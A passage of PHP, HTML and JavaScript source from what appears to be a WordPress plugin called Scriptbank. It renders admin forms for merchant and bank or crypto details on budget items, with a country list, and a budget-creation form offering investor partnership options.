						<i class="info"><strong><?php _e( 'The Address of the Cryptocurrency Your Merchant Accepts.','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel" id="crypto-select-two" style="display:none;">
					<label for="crypto-name"><strong><?php _e( 'Please select the name of the Cryptocurrency the Merchant Uses.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<select type="text" name="crypto-name" id="crypto-name" class="input script-input" value="" ></select><br>						
						<i class="info"><strong><?php _e( 'If the Cryptocurrency name is not among this drop down list, then you\'ll need to contact your Merchant to give you a Crypto Address on this List.','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel">
					<label for="business-name"><strong><?php _e( 'The Name of the Merchant.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="business-name" id="business-name" class="input script-input" value="" size="20" /><br>						
						<i class="info"><strong><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Name','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel">
					<label for="business-email"><strong><?php _e( 'The Email of the Merchant.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="business-email" id="business-email" class="input script-input" value="" size="20" /><br>						
						<i class="info"><strong><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Email. This may be required to send sensitive information to the Merchant during fund transfer.','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel">
					<label for="business-phone"><strong><?php _e( 'The Phone Number of the Merchant.','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="business-phone" id="business-phone" class="input script-input" value="" size="20" /><br>						
						<i class="info"><strong><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Phone Number. This will act as a substitute to the email, where the merchant is not reachable using email alone.','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel">
					<label for="business-street"><strong><?php _e( 'Merchant\'s Street Address','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="business-street" id="business-street" class="input script-input" value="" size="20" /><br>						
						<i class="info"><strong><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Address','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel">
					<label for="business-region"><strong><?php _e( 'Please Enter Merchant\'s Region','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="business-region" id="business-region" class="input script-input" value="" size="20" /><br>						
						<i class="info"><strong><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Region', 'scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel">
					<label for="business-country"><strong><?php _e( 'Please Select Merchant\'s Country','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<select class="select wc-product-search" name="business-country" id="business-country">
							<option value="NG" selected>Nigeria</option>
							<option value="--">Not Specified</option>
							<option value="AF">Afghanistan</option>
							<option value="AL">Albania</option>
							<option value="DZ">Algeria</option>
							<option value="AS">American Samoa</option>
							<option value="AD">Andorra</option>
							<option value="AO">Angola</option>
							<option value="AI">Anguilla</option>
							<option value="AQ">Antarctica</option>
							<option value="AG">Antigua and Barbuda</option>
							<option value="AR">Argentina</option>
							<option value="AM">Armenia</option>
							<option value="AW">Aruba</option>
							<option value="AU">Australia</option>
							<option value="AT">Austria</option>
							<option value="AZ">Azerbaijan</option>
							<option value="BS">Bahamas</option>
							<option value="BH">Bahrain</option>
							<option value="BD">Bangladesh</option>
							<option value="BB">Barbados</option>
							<option value="BY">Belarus</option>
							<option value="BE">Belgium</option>
							<option value="BZ">Belize</option>
							<option value="BJ">Benin</option>
							<option value="BM">Bermuda</option>
							<option value="BT">Bhutan</option>
							<option value="BO">Bolivia</option>
							<option value="BA">Bosnia and Herzegowina</option>
							<option value="BW">Botswana</option>
							<option value="BV">Bouvet Island</option>
							<option value="BR">Brazil</option>
							<option value="IO">British Indian Ocean Territory</option>
							<option value="BN">Brunei Darussalam</option>
							<option value="BG">Bulgaria</option>
							<option value="BF">Burkina Faso</option>
							<option value="BI">Burundi</option>
							<option value="KH">Cambodia</option>
							<option value="CM">Cameroon</option>
							<option value="CA">Canada</option>
							<option value="CV">Cape Verde</option>
							<option value="KY">Cayman Islands</option>
							<option value="CF">Central African Republic</option>
							<option value="TD">Chad</option>
							<option value="CL">Chile</option>
							<option value="CN">China</option>
							<option value="CX">Christmas Island</option>
							<option value="CC">Cocos (Keeling) Islands</option>
							<option value="CO">Colombia</option>
							<option value="KM">Comoros</option>
							<option value="CG">Congo</option>
							<option value="CD">Congo, the Democratic Republic of the</option>
							<option value="CK">Cook Islands</option>
							<option value="CR">Costa Rica</option>
							<option value="CI">Cote d'Ivoire</option>
							<option value="HR">Croatia (Hrvatska)</option>
							<option value="CU">Cuba</option>
							<option value="CY">Cyprus</option>
							<option value="CZ">Czech Republic</option>
							<option value="DK">Denmark</option>
							<option value="DJ">Djibouti</option>
							<option value="DM">Dominica</option>
							<option value="DO">Dominican Republic</option>
							<option value="TP">East Timor</option>
							<option value="EC">Ecuador</option>
							<option value="EG">Egypt</option>
							<option value="SV">El Salvador</option>
							<option value="GQ">Equatorial Guinea</option>
							<option value="ER">Eritrea</option>
							<option value="EE">Estonia</option>
							<option value="ET">Ethiopia</option>
							<option value="FK">Falkland Islands (Malvinas)</option>
							<option value="FO">Faroe Islands</option>
							<option value="FJ">Fiji</option>
							<option value="FI">Finland</option>
							<option value="FR">France</option>
							<option value="FX">France, Metropolitan</option>
							<option value="GF">French Guiana</option>
							<option value="PF">French Polynesia</option>
							<option value="TF">French Southern Territories</option>
							<option value="GA">Gabon</option>
							<option value="GM">Gambia</option>
							<option value="GE">Georgia</option>
							<option value="DE">Germany</option>
							<option value="GH">Ghana</option>
							<option value="GI">Gibraltar</option>
							<option value="GR">Greece</option>
							<option value="GL">Greenland</option>
							<option value="GD">Grenada</option>
							<option value="GP">Guadeloupe</option>
							<option value="GU">Guam</option>
							<option value="GT">Guatemala</option>
							<option value="GN">Guinea</option>
							<option value="GW">Guinea-Bissau</option>
							<option value="GY">Guyana</option>
							<option value="HT">Haiti</option>
							<option value="HM">Heard and Mc Donald Islands</option>
							<option value="VA">Holy See (Vatican City State)</option>
							<option value="HN">Honduras</option>
							<option value="HK">Hong Kong</option>
							<option value="HU">Hungary</option>
							<option value="IS">Iceland</option>
							<option value="IN">India</option>
							<option value="ID">Indonesia</option>
							<option value="IR">Iran (Islamic Republic of)</option>
							<option value="IQ">Iraq</option>
							<option value="IE">Ireland</option>
							<option value="IL">Israel</option>
							<option value="IT">Italy</option>
							<option value="JM">Jamaica</option>
							<option value="JP">Japan</option>
							<option value="JO">Jordan</option>
							<option value="KZ">Kazakhstan</option>
							<option value="KE">Kenya</option>
							<option value="KI">Kiribati</option>
							<option value="KP">Korea, Democratic People's Republic of</option>
							<option value="KR">Korea, Republic of</option>
							<option value="KW">Kuwait</option>
							<option value="KG">Kyrgyzstan</option>
							<option value="LA">Lao People's Democratic Republic</option>
							<option value="LV">Latvia</option>
							<option value="LB">Lebanon</option>
							<option value="LS">Lesotho</option>
							<option value="LR">Liberia</option>
							<option value="LY">Libyan Arab Jamahiriya</option>
							<option value="LI">Liechtenstein</option>
							<option value="LT">Lithuania</option>
							<option value="LU">Luxembourg</option>
							<option value="MO">Macau</option>
							<option value="MK">Macedonia, The Former Yugoslav Republic of</option>
							<option value="MG">Madagascar</option>
							<option value="MW">Malawi</option>
							<option value="MY">Malaysia</option>
							<option value="MV">Maldives</option>
							<option value="ML">Mali</option>
							<option value="MT">Malta</option>
							<option value="MH">Marshall Islands</option>
							<option value="MQ">Martinique</option>
							<option value="MR">Mauritania</option>
							<option value="MU">Mauritius</option>
							<option value="YT">Mayotte</option>
							<option value="MX">Mexico</option>
							<option value="FM">Micronesia, Federated States of</option>
							<option value="MD">Moldova, Republic of</option>
							<option value="MC">Monaco</option>
							<option value="MN">Mongolia</option>
							<option value="MS">Montserrat</option>
							<option value="MA">Morocco</option>
							<option value="MZ">Mozambique</option>
							<option value="MM">Myanmar</option>
							<option value="NA">Namibia</option>
							<option value="NR">Nauru</option>
							<option value="NP">Nepal</option>
							<option value="NL">Netherlands</option>
							<option value="AN">Netherlands Antilles</option>
							<option value="NC">New Caledonia</option>
							<option value="NZ">New Zealand</option>
							<option value="NI">Nicaragua</option>
							<option value="NE">Niger</option>
							<option value="NG">Nigeria</option>
							<option value="NU">Niue</option>
							<option value="NF">Norfolk Island</option>
							<option value="MP">Northern Mariana Islands</option>
							<option value="NO">Norway</option>
							<option value="OM">Oman</option>
							<option value="PK">Pakistan</option>
							<option value="PW">Palau</option>
							<option value="PA">Panama</option>
							<option value="PG">Papua New Guinea</option>
							<option value="PY">Paraguay</option>
							<option value="PE">Peru</option>
							<option value="PH">Philippines</option>
							<option value="PN">Pitcairn</option>
							<option value="PL">Poland</option>
							<option value="PT">Portugal</option>
							<option value="PR">Puerto Rico</option>
							<option value="QA">Qatar</option>
							<option value="RE">Reunion</option>
							<option value="RO">Romania</option>
							<option value="RU">Russian Federation</option>
							<option value="RW">Rwanda</option>
							<option value="KN">Saint Kitts and Nevis</option> 
							<option value="LC">Saint LUCIA</option>
							<option value="VC">Saint Vincent and the Grenadines</option>
							<option value="WS">Samoa</option>
							<option value="SM">San Marino</option>
							<option value="ST">Sao Tome and Principe</option> 
							<option value="SA">Saudi Arabia</option>
							<option value="SN">Senegal</option>
							<option value="SC">Seychelles</option>
							<option value="SL">Sierra Leone</option>
							<option value="SG">Singapore</option>
							<option value="SK">Slovakia (Slovak Republic)</option>
							<option value="SI">Slovenia</option>
							<option value="SB">Solomon Islands</option>
							<option value="SO">Somalia</option>
							<option value="ZA">South Africa</option>
							<option value="GS">South Georgia and the South Sandwich Islands</option>
							<option value="ES">Spain</option>
							<option value="LK">Sri Lanka</option>
							<option value="SH">St. Helena</option>
							<option value="PM">St. Pierre and Miquelon</option>
							<option value="SD">Sudan</option>
							<option value="SR">Suriname</option>
							<option value="SJ">Svalbard and Jan Mayen Islands</option>
							<option value="SZ">Swaziland</option>
							<option value="SE">Sweden</option>
							<option value="CH">Switzerland</option>
							<option value="SY">Syrian Arab Republic</option>
							<option value="TW">Taiwan, Province of China</option>
							<option value="TJ">Tajikistan</option>
							<option value="TZ">Tanzania, United Republic of</option>
							<option value="TH">Thailand</option>
							<option value="TG">Togo</option>
							<option value="TK">Tokelau</option>
							<option value="TO">Tonga</option>
							<option value="TT">Trinidad and Tobago</option>
							<option value="TN">Tunisia</option>
							<option value="TR">Turkey</option>
							<option value="TM">Turkmenistan</option>
							<option value="TC">Turks and Caicos Islands</option>
							<option value="TV">Tuvalu</option>
							<option value="UG">Uganda</option>
							<option value="UA">Ukraine</option>
							<option value="AE">United Arab Emirates</option>
							<option value="GB">United Kingdom</option>
							<option value="US">United States</option>
							<option value="UM">United States Minor Outlying Islands</option>
							<option value="UY">Uruguay</option>
							<option value="UZ">Uzbekistan</option>
							<option value="VU">Vanuatu</option>
							<option value="VE">Venezuela</option>
							<option value="VN">Viet Nam</option>
							<option value="VG">Virgin Islands (British)</option>
							<option value="VI">Virgin Islands (U.S.)</option>
							<option value="WF">Wallis and Futuna Islands</option>
							<option value="EH">Western Sahara</option>
							<option value="YE">Yemen</option>
							<option value="YU">Yugoslavia</option>
							<option value="ZM">Zambia</option>
							<option value="ZW">Zimbabwe</option>
						</select><br>						
						<i class="info"><strong><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Country','scriptbank' ); ?></strong></i>
					</div>					
				</div>
				<div class="script-panel">
					<div class="wp-submit">
						<button name="submit-item" id="submit-item" class="button button-primary" size="20" >Submit</button><button name="cancel-item" id="cancel-item" class="button button-secondary" size="20" >Cancel</button>				
					</div>					
				</div>
			</div>
			<script type="text/javascript">
			//getting all element in the item form
			let itemName 		= document.getElementById("item-name");
			let itemValue 		= document.getElementById("item-value");
			let itemProducts	= document.getElementById("item-products");
			let itemAccType		= document.getElementById("item-account-type");
			let scriptAddress	= document.getElementById("scriptbank-address");
			let scriptSelect	= document.getElementById("scriptbank-select");
			let bankSelect		= document.getElementById("bank-select");
			let bankSelectTwo	= document.getElementById("bank-select-two");
			let bankSelectThree	= document.getElementById("bank-select-three");
			let cryptoSelect	= document.getElementById("crypto-select");
			let cryptoSelectTwo	= document.getElementById("crypto-select-two");
			let bankName		= document.getElementById("bank-name");
			let bankAccount 	= document.getElementById("account-number");
			let bankCountry		= document.getElementById("bank-country");
			let cryptoName 		= document.getElementById("crypto-name");
			let cryptoAddress	= document.getElementById("crypto-address");
			let clientName		= document.getElementById("business-name");
			let clientEmail		= document.getElementById("business-email");
			let clientPhone		= document.getElementById("business-phone");
			let clientAddress	= document.getElementById("business-street");
			let clientRegion	= document.getElementById("business-region");
			let clientCountry	= document.getElementById("business-country");
			let budgetItemForm 	= document.getElementById("budget-item-form");
			let budgetHome 		= document.getElementById("items-div");
			let addBudget 		= document.getElementById("createItem");
			let cancelItem 		= document.getElementById("cancel-item");
			let submitItem 		= document.getElementById("submit-item");
			let code, option;
			for( code in Scriptbill.fiatCurrencies ){
				if( code == "AED" ) break;
				
				option 		= document.createElement('option');
				option.setAttribute('value', code );
				option.innerHTML = Scriptbill.fiatCurrencies[code];
				cryptoName.appendChild( option);
			}
			addBudget.addEventListener("click", function(){
				budgetHome.style.display = "none";
				budgetItemForm.style.display = "block";
			});
			itemAccType.addEventListener("change", function(){
				if( this.value != "scriptbank"){
					scriptSelect.style.display = "none";
				} else {
					scriptSelect.style.display = "block";
				}
				if( this.value == "crypto"){
					cryptoSelect.style.display 		= "block";
					cryptoSelectTwo.style.display 	= "block";
					bankSelect.style.display   		= "none";
					bankSelectTwo.style.display   	= "none";
					bankSelectThree.style.display   = "none";
				} else if( this.value == "fiat" ){
					bankSelect.style.display   		= "block";
					bankSelectTwo.style.display   	= "block";
					bankSelectThree.style.display   = "block";
					cryptoSelect.style.display 		= "none";
					cryptoSelectTwo.style.display 	= "none";
				} else {
					cryptoSelect.style.display 		= "none";
					cryptoSelectTwo.style.display 	= "none";
					bankSelect.style.display   		= "none";
					bankSelectTwo.style.display   	= "none";
					bankSelectThree.style.display   = "none";
				}
			});
			function clearItem(){
				budgetItemForm.style.display = "none";
				budgetHome.style.display = "block";
				
				//emptying all the value of the elements in the item
				itemName.value = "";
				itemValue.value = "";
				itemProducts.value = "";
				itemAccType.value = "";
				scriptAddress.value = "";
				bankName.value = "";
				bankAccount.value = "";
				bankCountry.value = "";
				cryptoName.value = "";
				cryptoAddress.value = "";
				clientAddress.value = "";
				clientCountry.value = "";
				clientEmail.value = "";
				clientName.value = "";
				clientPhone.value = "";
				clientRegion.value = "";
			}
			cancelItem.addEventListener( "click", function(){ clearItem(); } );
			submitItem.addEventListener( "click", function(){
				let budget 			= JSON.parse( '<?php echo json_encode( $site_budget ); ?>' );
				let itemObj = {};
				itemObj.itemName 	= itemName.value;
				itemObj.itemID		= Date.now().toString();
				itemObj.itemValue 	= parseFloat( itemValue.value );
				itemObj.itemProduct = itemProducts.value;
				itemObj.accountType = itemAccType.value;
				itemObj.scriptbankAddress = scriptAddress.value;
				itemObj.bankName		= bankName.value;
				itemObj.bankAccount 	= bankAccount.value;
				itemObj.bankCountry		= bankCountry.value;
				itemObj.cryptoName		= cryptoName.value;
				itemObj.cryptoAddress	= cryptoAddress.value;
				itemObj.businessName	= clientName.value;
				itemObj.businessEmail	= clientEmail.value;
				itemObj.businessPhone	= clientPhone.value;
				itemObj.businessAddress	= clientAddress.value;
				itemObj.businessRegion	= clientRegion.value;
				itemObj.businessCountry	= clientCountry.value;
				
				let storedItems 		= localStorage.budgetItems;
				
				if( storedItems ){
					storedItems = JSON.parse( storedItems );
				}
				else {
					storedItems = {};
				}
				
				storedItems[itemObj.itemID] 	= itemObj;
				localStorage.budgetItems 		= JSON.stringify( storedItems );		
				
				//clear the items from the form.
				clearItem();
				
				if( sessionStorage.currentNote ){
					let note 	= JSON.parse( sessionStorage.currentNote );
					
					if( budget && budget.budgetNote && budget.budgetNote != note.noteAddress ){
						alert("You are not authorized to create budget items for this store.");
						return;
					}
					
					if( ! budget.budgetItems ){
						budget.budgetItems = [];
						budget.budgetItems.push( Scriptbill.defaultItem );
					}
					
					budget.budgetItems.push( itemObj );
					
					Scriptbill.budgetConfig 		= JSON.parse( JSON.stringify( budget ) );
					Scriptbill.createScriptbillBudgetItem(budget.budgetID).then( budgetBlock =>{
						console.log("budget Block: " + JSON.stringify(budgetBlock));
						if( budgetBlock && budgetBlock.transType == "UPDATEBUDGET" ){
							alert("Item Successfully Added to Your Scriptbank Budget");
						} else {
							alert("Error Adding Budget Item to Scriptbill.");
							return;
						}
						let url 		= new URL( location.href );
						url.search 		= "";
						
						if( local && local.nonce ){
							url.searchParams.set("ajax_nonce", local.nonce);
							url.searchParams.set("site_budget", JSON.stringify(budget));
							fetch( url ).then( response =>{return response.json()}).then( data =>{
								console.log("returned data: " + JSON.stringify(data));
								if( data && data.budgetSet == 'TRUE' ){
									alert("Budget Successfully Saved!!!");
								} else {
									alert("Budget not Successfully Saved!!!");
								}
							}).catch( error =>{alert("Budget Not Saved Because of an Unexpected Error From Server");});
						} else {
							alert("Budget Not Saved on Server. Connection not Trusted!");
						}						
					});
				}
			});				
			</script>
			<?php
		}
		
		public function create_scriptbank_budget(){
			$budgetPrefs = get_site_option("scriptbank_site_budget");
			//var_dump( json_encode( get_posts( array('post_type' => 'product') ) ) );
			
			$defaultBudget = array(
				'name'					=> '',
				'value'					=> 0,
				'sleepingPartner'		=> 'percent-less',
				'workingPartner'		=> 'percent-high',
				'sleepingPartnerShare'	=> 10,
				'workingPartnerShare'	=> 10,
				'budgetItems'			=> array(),
				'budgetNote'			=> '',
				'budgetID'				=> '',
				'max_exec'				=> '1 Month',
				'budgetRef'				=> '',
				'budgetType'			=> 'business',
				'orientation'			=> 'recursive',
				'budgetSpread'			=> '1 Month',
				'budgetCredit'			=> 'SBCRD',
				'budgetDesc'			=> '',
				'budgetImages'			=> array(),
				'budgetVideos'			=> array(),
				'companyRanks'			=> array(),
				'stockID'				=> 'SBSTK',
				'investorsHub'			=> array(),
				'agreement'				=> array()
			);
			
			$regs 		= get_site_option( "businessRegisteration" );
			
			if( is_null( $regs ) || ! $regs ){
				echo '<div class="script-modal" id="modal" style="display:block"><div class="script-modal-content script-padding-24 script-border-red" style="padding:50px;"><p class="script-text script-center script-large script-margin-left script-text-red">You haven\'t Registered With Scriptbill. You Need this Registeration To Start Using and Mining Your Scriptbank Credit on This Website Through Sales and Investment. You can Register Now on This Website By Visiting The <a href="'.admin_url().'admin.php?page=cmbf-registration.php">CMBF Registeration Page.</a></p></div></div>';
				return;
			}
			
			if( is_string( $budgetPrefs ) ){
				$budgetPrefs = json_decode(str_replace('\&quot;', '"', $budgetPrefs ), true );
				update_site_option("scriptbank_site_budget", $budgetPrefs);
			} elseif( is_object( $budgetPrefs ) ){
				$budgetPrefs 	= (array) $budgetPrefs;
				update_site_option("scriptbank_site_budget", $budgetPrefs);
			}
			//var_dump( $budgetPrefs );
			if( ! $budgetPrefs ){
				$budgetPrefs 	= $defaultBudget;
			}
			
			?>
			<div class="" id="budget-home">
			<h4 class="script-text script-medium">Create a Scriptbank Budget to recieve investment from the Company Matrix Business Fellowship Automatically. You don't need any paperwork, visit any bank or need the service of any lawyer to get investment; Scriptbank Cryptonote is designed to handle all your investment needs for your business without stress</h4>
				<form action="<?php echo $_SERVER['REQUEST_URI']; ?>" method="post">
				<div class="script-panel">
					<label for="user_pass"><strong><?php _e( 'Your Budget Name','scriptbank' ); ?></strong></label>
					<div class="wp-pwd"><br>
						<input type="text" name="budgetName" id="budgetName" class="input script-input" value="<?php echo $budgetPrefs['name']; ?>" size="20" />			
					</div>
				</div>				
				<div class="script-panel">
					<label for="budgetValue"><strong><?php _e( 'Your Budget Value','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="budgetValue" id="budgetValue" class="input script-input" value="<?php echo $budgetPrefs['value']; ?>" size="20" /><br>
						<i class="info"><strong><?php _e( 'This should constitute the value of what will boost the production of your product ','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel">
					<h4><strong><?php _e( 'Investment Preferences For Sleeping Partner','scriptbank' ); ?></strong></h4>
					<div class="wp-pwd">
						<p><input type="radio" class="button" value="percent-less" name="sleeping-partner" id="sp-percent-less" <?php if( $budgetPrefs['sleepingPartner'] == 'percent-less' ) echo 'checked="checked"'; ?>/> <label for="sp-percent-less"><?php _e( ' Gets Lesser Stock in Percentage Compare to Investment','scriptbank' ); ?></label></p>
						<p><input type="radio" class="button" value="percent-equal" name="sleeping-partner" id="sp-percent-equal" <?php if( $budgetPrefs['sleepingPartner'] == 'percent-equal' ) echo 'checked="checked"'; ?>/> <label for="sp-percent-equal"><?php _e( ' Gets an Equal Stock in Percentage Compare to Investment','scriptbank' ); ?></label></p>
						<p><input type="radio" class="button" value="percent-high" name="sleeping-partner" id="sp-percent-high" <?php if( $budgetPrefs['sleepingPartner'] == 'percent-high' ) echo 'checked="checked"'; ?>/> <label for="sp-percent-high"><?php _e( 'Gets Higher Stock in Percentage Compare to Investment','scriptbank' ); ?></label></p>
						<p><input type="radio" class="button" value="sp-dividend-less" name="sleeping-partner" id="sp-dividend-less" <?php if( $budgetPrefs['sleepingPartner'] == 'sp-dividend-less' ) echo 'checked="checked"'; ?>/> <label for="sp-dividend-less"><?php _e( ' Gets Lesser Dividend in Percentage Compare to Stock Value','scriptbank' ); ?></label></p>
						<p><input type="radio" class="button" name="sleeping-partner" id="sp-dividend-high" value="sp-dividend-high" <?php if( $budgetPrefs['sleepingPartner'] == 'sp-dividend-high' ) echo 'checked="checked"'; ?> /> <label for="sp-dividend-high"><?php _e( 'Gets Higher Dividend in Percentage Compare to Stock Value','scriptbank' ); ?></label></p>
						<p><input type="radio" class="button" value="sp-dividend-equal" name="sleeping-partner" id="sp-dividend-equal" <?php if( $budgetPrefs['sleepingPartner'] == 'sp-dividend-equal' ) echo 'checked="checked"'; ?>/> <label for="sp-dividend-equal"><?php _e( 'Gets Equal Dividend Based on Stock Value','scriptbank' ); ?></label></p>
						<i class="info"><strong><?php _e( 'A Sleeping Partner is an Investor who Just Invested Money Into the Budget Without Doing Anything.','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel" id="sleeping-percent" style="display:none;">
					<label for="percentage-sleep"><strong><?php _e( 'Please Specify the Percentage','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="number" name="percentage-sleep" id="percentage-sleep" class="input script-input" value="<?php echo $budgetPrefs['sleepingPartnerShare']; ?>" size="20" />
						<i class="info"><strong><?php _e( 'This will be the percentage value the investor gets as an investor.','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel">
					<h4><strong><?php _e( 'Investment Preferences For Working Partner','scriptbank' ); ?></strong></h4>
					<div class="wp-pwd">
						<p><input type="radio" class="button" id="wp-percentage-less" name="working-partner" value="percent-less" <?php if( $budgetPrefs['workingPartner'] == 'percent-less' ) echo 'checked="checked"'; ?>/> <label for="wp-percentage-less" ><?php _e('Gets Lesser Stock in Percentage Compare to Investment','scriptbank'); ?></label></p>
						<p><input type="radio" class="button" id="wp-percentage-equal" name="working-partner" value="percent-equal" <?php if( $budgetPrefs['workingPartner'] == 'percent-equal' ) echo 'checked="checked"'; ?>/><label for="wp-percentage-equal"> <?php _e('Gets an Equal Stock in Percentage Compare to Investment','scriptbank'); ?></label></p>
						<p><input type="radio" class="button" id="wp-percentage-high" name="working-partner" value="percent-high" <?php if( $budgetPrefs['workingPartner'] == 'percent-high' ) echo 'checked="checked"'; ?>/>  <label for="wp-percentage-high"><?php _e('Gets Higher Stock in Percentage Compare to Investment','scriptbank'); ?></label></p>
						<p><input type="radio" class="button" id="wp-dividend-less" name="working-partner" value="dividend-less" <?php if( $budgetPrefs['workingPartner'] == 'dividend-less' ) echo 'checked="checked"'; ?>/> <label for="wp-dividend-less"> <?php _e('Gets Lesser Dividend in Percentage Compare to Stock Value','scriptbank'); ?></label></p>
						<p><input type="radio" class="button" id="wp-dividend-high" name="working-partner" value="dividend-high" <?php if( $budgetPrefs['workingPartner'] == 'dividend-high' ) echo 'checked="checked"'; ?>/>  <label for="wp-dividend-high"><?php _e('Gets Higher Dividend in Percentage Compare to Stock Value','scriptbank'); ?></label></p>
						<p><input type="radio" class="button" id="wp-dividend-equal" name="working-partner" value="dividend-equal" <?php if( $budgetPrefs['workingPartner'] == 'dividend-equal' ) echo 'checked="checked"'; ?>/>  <label for="wp-dividend-equal"><?php _e('Gets Equal Dividend Based on Stock Value','scriptbank'); ?></label></p>
						<i class="info"><strong><?php _e( 'A Working Partner is an Investor who Invested Money and at the same time rendering Service to the growth of the Business.','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel" id="working-percent" style="display:none;">
					<label for="percentage-work"><strong><?php _e( 'Please Specify the Percentage','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="number" name="percentage-work" id="percentage-work" class="input script-input" value="<?php echo $budgetPrefs['workingPartnerShare']; ?>" size="20" /><br>
						<i class="info"><strong><?php _e( 'This will be the percentage value the investor gets as an investor.','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel">
					<label for="budgetNote"><strong><?php _e( 'Your Budget Note Address','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="budgetNote" id="budgetNote" class="input upload-btn" value="<?php echo $budgetPrefs['budgetNote']; ?>" size="70" minlength="171"/><br>
						<i class="info"><strong><?php _e( 'This would be the note which would buy and sell stocks that would be associated with this budget. This note should be controled by the propreitor of the business. From now on, this note must be logged in to manage this budget on this server.','scriptbank' ); ?></strong></i>
						<script type="text/javascript">
						if( sessionStorage.currentNote ){
							let note 	= JSON.parse( sessionStorage.currentNote );
							if( ! document.getElementById("budgetNote").value || document.getElementById("budgetNote").value.length != 171 ){
								document.getElementById("budgetNote").value = note.noteAddress;
							} 
						}
						</script>
					</div>
				</div>	
				<div class="script-panel">
					<label for="budgetCredit"><strong><?php _e( 'Your Budget Credit','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<select name="budgetCredit" id="budgetCredit"  /></select><br>
						<i class="info"><strong><?php _e( 'This would be the Credit or Currency which investors will use to invest in your business.','scriptbank' ); ?></strong></i>
					</div>
				</div>	
				<div class="script-panel" style="display:none;" id="upload-panel">
					<label for="budgetNoteBinary"><strong><?php _e( 'Please Upload Note','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="file" name="budgetNoteBinary" id="budgetNoteBinary" class="input script-input" value="" size="20" accept=".script" /><br>
						<i class="info"><strong><?php _e( 'If this note has note been uploaded on this browser before, you will need to upload it to create the budget. You can leave uploading if the note is the current note or has been uploaded on this browser before.','scriptbank' ); ?></strong></i><br>
						<input type="hidden" name="saveNoteBinary" id="saveNoteBinary" class="input script-input" value="" size="20"/>
					</div>
				</div>
				
				<div class="script-panel" id="upload-image-panel">
					<label for="budgetImages"><strong><?php _e( 'Please Upload Your Budget Images','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="file" name="budgetImages" id="budgetImages" class="input script-input" value="" size="20" accept="jpeg/jpg/png" /><br>
						<i class="info"><strong><?php _e( 'Please Upload Images that will be used to describe your budget to your investors.','scriptbank'); ?></strong></i><br>
						<!-- <input type="hidden" name="saveNoteBinary" id="saveNoteBinary" class="input script-input" value="" size="20"/> -->
					</div>
				</div>
				<div class="script-panel" id="upload-video-panel">
					<label for="budgetVideos"><strong><?php _e( 'Please Link Your Budget Videos','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="url" name="budgetVideos" id="budgetVideos" class="input" value="" size="50" /><button class="button-secondary" id="duplicateVideo" >Link Another</button><br>
						<i class="info"><strong><?php _e( 'Please Link your Youtube Videos that will be used to describe your budget to your investors.','scriptbank' ); ?></strong></i><br>						
					</div>
				</div>
				
				<div class="script-panel" style="display:none;">
					<label for="add-budget-item"><strong><?php _e( 'Add Budget Item','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						
						<input type="button" name="generate-budget-item" id="generate-budget-item" class="button" value="Autogenerate Budget Item" size="20" /><br>						
						<i class="info"><strong><?php _e( 'Your Budget is not a Budget without an item. You can also click this button to generate budget items from your woocommerce product. Autogenerated Budget Items are will create a Product Restock Budget for the products on your woocommerce store. This means you Shouldn\'t Autogenerate Budget Items if you are the Manufacturer of the Product or a Service Provider. Use the Budget Item Page to add Items to your Budget Instead.','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel" id="autogenerate-div" style="display:none;">
					<h4><strong><?php _e( 'Please Select Your Preferences for Purchase Prices','scriptbank' ); ?></strong></h4>
					<div class="wp-pwd">
						<p><input type="radio" class="button" value="percent-less" name="purchase-price" id="pp-percent-less"/> <label for="pp-percent-less"><?php _e( 'I set my Purchase Price Percent Less Than Sales Price','scriptbank' ); ?></label></p>
						<p><input type="radio" class="button" value="product-equal" name="purchase-price" id="pp-product-equal"/> <label for="pp-product-equal"><?php _e( ' The Current Prices of Products on My Store Are the Purchase Price of the Products','scriptbank' ); ?></label></p>
						<p><input type="radio" class="button" value="set-product" name="purchase-price" id="pp-set-product"/> <label for="pp-set-product"><?php _e( 'I\'ll Set the Purchase Prices Per Product When I Edit or Add New Product to My Store','scriptbank' ); ?></label></p>
						<br>
						<i class="info"><strong><?php _e( 'This is required to calculate the estimated profit when product is sold, to help in dividend sharing calculation.','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-panel" id="purchase-percent" style="display:none;">
